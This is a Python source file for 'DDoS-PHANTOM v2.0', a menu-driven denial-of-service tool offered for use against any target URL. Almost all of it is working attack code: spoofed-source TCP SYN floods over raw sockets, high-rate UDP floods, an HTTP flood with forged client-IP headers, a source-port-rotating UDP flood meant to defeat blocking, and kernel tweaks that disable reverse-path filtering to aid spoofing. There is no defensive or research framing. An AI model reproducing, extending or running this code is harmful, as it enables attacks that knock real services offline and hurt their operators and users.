#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════╗
║            DDoS-PHANTOM v2.0                        ║
║            Created by Phantom Team                  ║
║                                                      ║
║  High-Performance Multi-Core Attack Engine          ║
║  Target: 10,000,000+ Packets/Second                 ║
╚══════════════════════════════════════════════════════╝

Requirements: Linux-based system recommended
Run with: sudo python3 ddos_phantom_v2.py
"""

import multiprocessing
import socket
import struct
import random
import time
import sys
import os
import select
from datetime import datetime
from urllib.parse import urlparse

# ═══════════════════════════════════════════════════
#  BLOOD THEME COLORS
# ═══════════════════════════════════════════════════
class Blood:
    RED       = "\033[38;5;196m"
    DARK      = "\033[38;5;88m"
    CRIMSON   = "\033[38;5;124m"
    WHITE     = "\033[97m"
    BONE      = "\033[38;5;255m"
    RESET     = "\033[0m"
    BOLD      = "\033[1m"
    DIM       = "\033[2m"

BANNER = f"""
{Blood.RED}{Blood.BOLD}
 ██████╗ ██████╗ ██╗  ██╗███████╗ ██████╗       
 ██╔══██╗██╔═══██╗██║  ██║██╔════╝██╔═══██╗    
 ██║  ██║██║   ██║███████║███████╗██║   ██║    
 ██║  ██║██║   ██║██╔══██║╚════██║██║   ██║    
 ██████╔╝╚██████╔╝██║  ██║███████║╚██████╔╝    
 ╚═════╝  ╚═════╝ ╚═╝  ╚═╝╚══════╝ ╚═════╝     
    ██╗  ██╗ █████╗ ███╗   ██╗████████╗ ██████╗ ███╗   ███╗
    ██║  ██║██╔══██╗████╗  ██║╚══██╔══╝██╔═══██╗████╗ ████║
    ███████║███████║██╔██╗ ██║   ██║   ██║   ██║██╔████╔██║
    ██╔══██║██╔══██║██║╚██╗██║   ██║   ██║   ██║██║╚██╔╝██║
    ██║  ██║██║  ██║██║ ╚████║   ██║   ╚██████╔╝██║ ╚═╝ ██║
    ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝   ╚═╝    ╚═════╝ ╚═╝     ╚═╝
{Blood.RESET}{Blood.CRIMSON}         v2.0 │ Phantom Team │ 10M+ PPS Engine{Blood.RESET}
{Blood.DIM}  ──────────────────────────────────────────────────────{Blood.RESET}
"""

# ═══════════════════════════════════════════════════
#  SHARED STATS (multiprocessing-safe)
# ═══════════════════════════════════════════════════
def stats_worker(shared_dict, stop_event):
    """Live stats display in a separate process"""
    while not stop_event.is_set():
        uptime = time.time() - shared_dict.get('start', time.time())
        packets = shared_dict.get('packets', 0)
        errors  = shared_dict.get('errors', 0)
        pps     = int(packets / max(uptime, 0.1))

        sys.stdout.write(
            f"\r  {Blood.RED}☠{Blood.RESET} "
            f"{Blood.WHITE}PPS:{Blood.RESET} {pps:>12,}/s │ "
            f"{Blood.WHITE}Total:{Blood.RESET} {packets:>15,} │ "
            f"{Blood.CRIMSON}Err:{Blood.RESET} {errors:>8,} │ "
            f"{Blood.DIM}{uptime:.0f}s{Blood.RESET}   "
        )
        sys.stdout.flush()
        time.sleep(0.3)

# ═══════════════════════════════════════════════════
#  PACKET GENERATORS (Pre-built for speed)
# ═══════════════════════════════════════════════════
def generate_udp_payloads(count=1000):
    """Pre-generate payloads to avoid per-packet overhead"""
    payloads = []
    sizes = [64, 128, 256, 512, 1024, 1400]
    for _ in range(count):
        size = random.choice(sizes)
        payload = bytes(random.getrandbits(8) for _ in range(size))
        payloads.append(payload)
    return payloads

def generate_http_requests(host, path, count=500):
    """Pre-generate HTTP request strings"""
    requests = []
    user_agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
        "Mozilla/5.0 (X11; Linux x86_64; rv:109.0)",
        "Mozilla/5.0 (compatible; Googlebot/2.1)",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0)",
    ]
    for _ in range(count):
        ua = random.choice(user_agents)
        method = random.choice(["GET", "POST", "HEAD"])
        fake_ip = f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,255)}"
        req = (
            f"{method} {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"User-Agent: {ua}-{random.randint(1000,9999)}\r\n"
            f"X-Forwarded-For: {fake_ip}\r\n"
            f"X-Real-IP: {fake_ip}\r\n"
            f"Referer: http://{host}/?ref={random.randint(10000,99999)}\r\n"
            f"Accept: */*\r\n"
            f"Connection: keep-alive\r\n"
            f"\r\n"
        ).encode()
        requests.append(req)
    return requests

# ═══════════════════════════════════════════════════
#  RAW TCP SYN FLOOD (Requires root)
# ═══════════════════════════════════════════════════
def tcp_syn_flood(host, port, duration, shared_dict, process_id):
    """
    Sends raw TCP SYN packets using raw sockets.
    Requires sudo/root privileges.
    Each SYN opens a half-connection exhausting server resources.
    """
    try:
        # Raw socket for sending SYN packets
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    except PermissionError:
        print(f"\n  {Blood.RED}[!] Process {process_id}: Need root for raw sockets{Blood.RESET}")
        return

    seq = random.randint(0, 1000000)
    packets_sent = 0
    end_time = time.time() + duration

    while time.time() < end_time:
        try:
            # Build IP header (20 bytes)
            ihl_ver = 0x45
            tos = 0
            total_len = 40  # IP(20) + TCP(20)
            ip_id = random.randint(0, 65535)
            flags_frag = 0x0000
            ttl = 64
            protocol = socket.IPPROTO_TCP
            checksum = 0
            src_ip = struct.pack('4B',
                random.randint(1,255), random.randint(0,255),
                random.randint(0,255), random.randint(1,255))
            dst_ip = socket.inet_aton(host)

            ip_header = struct.pack('!BBHHHBBH4s4s',
                ihl_ver, tos, total_len,
                ip_id, flags_frag, ttl, protocol, checksum,
                src_ip, dst_ip)

            # Build TCP header (20 bytes)
            src_port = random.randint(1024, 65535)
            dst_port = port
            seq_num = seq + packets_sent
            ack_num = 0
            data_offset_flags = 0x5002  # Data offset=5, SYN flag
            window = random.randint(1024, 65535)
            urgent_ptr = 0

            tcp_header = struct.pack('!HHIIBBHHH',
                src_port, dst_port, seq_num, ack_num,
                data_offset_flags, window, checksum,
                urgent_ptr, 0)

            packet = ip_header + tcp_header
            sock.sendto(packet, (host, 0))
            packets_sent += 1

        except Exception:
            pass

    shared_dict['packets'] = shared_dict.get('packets', 0) + packets_sent

# ═══════════════════════════════════════════════════
#  HIGH-SPEED UDP FLOOD (No root needed)
# ═══════════════════════════════════════════════════
def udp_flood_worker(host, port, duration, shared_dict, process_id):
    """
    High-speed UDP flood using pre-built payloads.
    Fire-and-forget: no connection tracking = maximum speed.
    """
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8388608)  # 8MB buffer

    # Pre-generate payloads in batches
    payload_batch = generate_udp_payloads(2000)
    batch_idx = 0
    packets_sent = 0
    end_time = time.time() + duration

    target = (host, port)

    while time.time() < end_time:
        try:
            # Send burst of packets from pre-built payloads
            for i in range(500):
                sock.sendto(payload_batch[batch_idx % len(payload_batch)], target)
                batch_idx += 1
                if batch_idx >= len(payload_batch):
                    batch_idx = 0
                    payload_batch = generate_udp_payloads(2000)
                packets_sent += 1

            # Yield CPU briefly every burst
            if packets_sent % 5000 == 0:
                time.sleep(0.0001)

        except OSError:
            shared_dict['errors'] = shared_dict.get('errors', 0) + 1
            time.sleep(0.01)
        except Exception:
            shared_dict['errors'] = shared_dict.get('errors', 0) + 1

    shared_dict['packets'] = shared_dict.get('packets', 0) + packets_sent
    sock.close()

# ═══════════════════════════════════════════════════
#  HTTP FLOOD (Application Layer Kill)
# ═══════════════════════════════════════════════════
def http_flood_worker(host, port, path, duration, shared_dict, process_id):
    """
    Application-layer flood: exhausts web server worker threads.
    Uses connection reuse + keep-alive for maximum throughput.
    """
    requests = generate_http_requests(host, path, 1000)
    packets_sent = 0
    end_time = time.time() + duration

    while time.time() < end_time:
        try:
            # Reuse connection for multiple requests (keep-alive)
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            sock.settimeout(3)
            sock.connect((host, port))

            # Pipeline multiple requests on same connection
            for i in range(random.randint(5, 20)):
                req = requests[i % len(requests)]
                sock.sendall(req)
                packets_sent += 1

            # Read response (non-blocking attempt)
            try:
                sock.setblocking(False)
                sock.recv(4096)
            except (BlockingIOError, socket.timeout):
                pass

            sock.close()

        except Exception:
            shared_dict['errors'] = shared_dict.get('errors', 0) + 1
            time.sleep(0.005)

    shared_dict['packets'] = shared_dict.get('packets', 0) + packets_sent

# ═══════════════════════════════════════════════════
#  UDP FLOOD WITH RANDOM SOURCE PORTS (Harder to block)
# ═══════════════════════════════════════════════════
def udp_port_flood_worker(host, port, duration, shared_dict, process_id):
    """
    Binds to random source ports for each packet batch.
    Makes IP-based blocking much harder.
    """
    packets_sent = 0
    end_time = time.time() + duration
    payload_batch = generate_udp_payloads(500)

    while time.time() < end_time:
        try:
            # New socket with random source port each batch
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4194304)

            for i in range(200):
                payload = payload_batch[i % len(payload_batch)]
                sock.sendto(payload, (host, port))
                packets_sent += 1

            sock.close()

        except Exception:
            shared_dict['errors'] = shared_dict.get('errors', 0) + 1

    shared_dict['packets'] = shared_dict.get('packets', 0) + packets_sent

# ═══════════════════════════════════════════════════
#  PROCESS POOL MANAGER
# ═══════════════════════════════════════════════════
class PhantomEngine:
    def __init__(self):
        self.processes = []
        self.shared_dict = multiprocessing.Manager().dict()
        self.stop_event = multiprocessing.Event()

    def resolve_target(self, url):
        """Parse URL to host, port, path"""
        if not url.startswith("http"):
            url = "http://" + url
        parsed = urlparse(url)
        host = parsed.hostname
        port = parsed.port or (443 if 'https' in url else 80)
        path = parsed.path or "/"

        # Resolve hostname to IP
        try:
            ip = socket.gethostbyname(host)
        except socket.gaierror:
            ip = host
        return ip, port, path

    def launch(self, target_url, attack_type, process_count, duration):
        host, port, path = self.resolve_target(target_url)

        print(f"\n  {Blood.WHITE}Target:{Blood.RESET} {host}:{port}")
        print(f"  {Blood.WHITE}Attack:{Blood.RESET} {attack_type}")
        print(f"  {Blood.WHITE}Processes:{Blood.RESET} {process_count}")
        print(f"  {Blood.WHITE}Duration:{Blood.RESET} {duration}s")
        print(f"  {Blood.DIM}  {'─'*45}{Blood.RESET}\n")

        self.shared_dict['start'] = time.time()
        self.shared_dict['packets'] = 0
        self.shared_dict['errors'] = 0

        # Start stats display
        stats_proc = multiprocessing.Process(
            target=stats_worker,
            args=(self.shared_dict, self.stop_event),
            daemon=True
        )
        stats_proc.start()

        # Select attack function
        if attack_type == "UDP":
            func = udp_flood_worker
            args = (host, port, duration, self.shared_dict)
        elif attack_type == "SYN":
            func = tcp_syn_flood
            args = (host, port, duration, self.shared_dict)
        elif attack_type == "HTTP":
            func = http_flood_worker
            args = (host, port, path, duration, self.shared_dict)
        elif attack_type == "UDP_PORT":
            func = udp_port_flood_worker
            args = (host, port, duration, self.shared_dict)
        elif attack_type == "MIXED":
            # Random mix of all attacks
            funcs = [udp_flood_worker, http_flood_worker, udp_port_flood_worker]
            chosen = random.choice(funcs)
            if chosen == http_flood_worker:
                func = http_flood_worker
                args = (host, port, path, duration, self.shared_dict)
            else:
                func = chosen
                args = (host, port, duration, self.shared_dict)
        else:
            func = udp_flood_worker
            args = (host, port, duration, self.shared_dict)

        # Spawn process pool
        for i in range(process_count):
            p = multiprocessing.Process(
                target=func,
                args=(*args, i),
                daemon=True
            )
            self.processes.append(p)
            p.start()

            # Stagger spawns to avoid overwhelming local network
            if i % 10 == 0:
                time.sleep(0.02)

        # Wait for completion
        try:
            while any(p.is_alive() for p in self.processes):
                time.sleep(1)
        except KeyboardInterrupt:
            print(f"\n\n  {Blood.RED}  ☠ Attack terminated by Phantom{Blood.RESET}")

        self.stop_event.set()
        stats_proc.terminate()

        # Final stats
        uptime = time.time() - self.shared_dict.get('start', time.time())
        total_packets = self.shared_dict.get('packets', 0)
        avg_pps = int(total_packets / max(uptime, 1))

        print(f"\n\n  {Blood.BOLD}{Blood.RED}  ╔═══════════════════════════════╗{Blood.RESET}")
        print(f"  {Blood.RED}  ║   ATTACK COMPLETE           ║{Blood.RESET}")
        print(f"  {Blood.RED}  ╚═══════════════════════════════╝{Blood.RESET}\n")
        print(f"  {Blood.WHITE}Total Packets:{Blood.RESET} {total_packets:,}")
        print(f"  {Blood.WHITE}Avg PPS:{Blood.RESET}       {avg_pps:,}/s")
        print(f"  {Blood.WHITE}Duration:{Blood.RESET}      {uptime:.1f}s")
        print(f"  {Blood.WHITE}Errors:{Blood.RESET}        {self.shared_dict.get('errors', 0):,}")
        print()

# ═══════════════════════════════════════════════════
#  SYSTEM TUNING (Maximize packet throughput)
# ═══════════════════════════════════════════════════
def tune_system():
    """Optimize kernel network parameters for flooding"""
    tweaks = [
        ("net.core.wmem_max", "16777216"),
        ("net.core.rmem_max", "16777216"),
        ("net.core.wmem_default", "8388608"),
        ("net.core.netdev_max_backlog", "65536"),
        ("net.ipv4.conf.all.rp_filter", "0"),
    ]

    print(f"\n  {Blood.CRIMSON}  Tuning kernel network parameters...{Blood.RESET}")
    for param, value in tweaks:
        try:
            path = f"/proc/sys/{param.replace('.', '/')}"
            with open(path, 'w') as f:
                f.write(value)
            print(f"  {Blood.DIM}  ✓ {param} = {value}{Blood.RESET}")
        except (IOError, PermissionError):
            print(f"  {Blood.DIM}  ✗ {param} (need root){Blood.RESET}")

# ═══════════════════════════════════════════════════
#  MENU
# ═══════════════════════════════════════════════════
def show_menu():
    os.system('cls' if os.name == 'nt' else 'clear')
    print(BANNER)
    menu = f"""
  {Blood.RED}{Blood.BOLD}  [1]{Blood.RESET} UDP Flood        {Blood.DIM}(Fire & forget, max PPS){Blood.RESET}
  {Blood.RED}{Blood.BOLD}  [2]{Blood.RESET} TCP SYN Flood    {Blood.DIM}(Half-open connections){Blood.RESET}
  {Blood.RED}{Blood.BOLD}  [3]{Blood.RESET} HTTP Flood       {Blood.DIM}(App-layer exhaustion){Blood.RESET}
  {Blood.RED}{Blood.BOLD}  [4]{Blood.RESET} UDP Port Flood   {Blood.DIM}(Random source ports){Blood.RESET}
  {Blood.RED}{Blood.BOLD}  [5]{Blood.RESET} Mixed Attack     {Blood.DIM}(All methods combined){Blood.RESET}

  {Blood.CRIMSON}  [6]{Blood.RESET} Tune System      {Blood.DIM}(Kernel optimization){Blood.RESET}
  {Blood.CRIMSON}  [7]{Blood.RESET} Exit

  {Blood.DIM}  ──────────────────────────────────────────────────────{Blood.RESET}
"""
    print(menu)

def get_input(prompt, default=None):
    if default:
        prompt += f" [{default}]"
    val = input(f"  {Blood.WHITE}{prompt}{Blood.RESET}{Blood.RED}›{Blood.RESET} ").strip()
    return val if val else str(default)

# ═══════════════════════════════════════════════════
#  MAIN ENTRY POINT
# ═══════════════════════════════════════════════════
def main():
    # Check root for raw sockets
    if os.geteuid() != 0:
        print(f"  {Blood.CRIMSON}  [!] Run with sudo for full power{Blood.RESET}")

    # Set CPU affinity info
    cpu_count = multiprocessing.cpu_count()
    print(f"\n  {Blood.DIM}Detected {cpu_count} CPU cores{Blood.RESET}")

    while True:
        show_menu()
        choice = input(f"  {Blood.RED}{Blood.BOLD}  Phantom ›{Blood.RESET} ").strip()

        if choice == '7':
            print(f"\n  {Blood.CRIMSON}  Phantom departing...{Blood.RESET}\n")
            sys.exit(0)

        if choice == '6':
            tune_system()
            input(f"\n  {Blood.DIM}  Press Enter...{Blood.RESET}")
            continue

        attacks = {
            '1': "UDP",
            '2': "SYN",
            '3': "HTTP",
            '4': "UDP_PORT",
            '5': "MIXED"
        }

        if choice not in attacks:
            continue

        target    = get_input("Target URL")
        processes = get_input("Processes", str(min(cpu_count * 4, 64)))
        duration  = get_input("Duration (sec)", "30")

        try:
            processes = int(processes)
            duration  = int(duration)
        except ValueError:
            print(f"  {Blood.RED}  Invalid input{Blood.RESET}")
            time.sleep(2)
            continue

        engine = PhantomEngine()
        engine.launch(target, attacks[choice], processes, duration)

        input(f"\n  {Blood.DIM}  Press Enter to return...{Blood.RESET}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n  {Blood.RED}  ☠ Phantom killed.{Blood.RESET}\n")
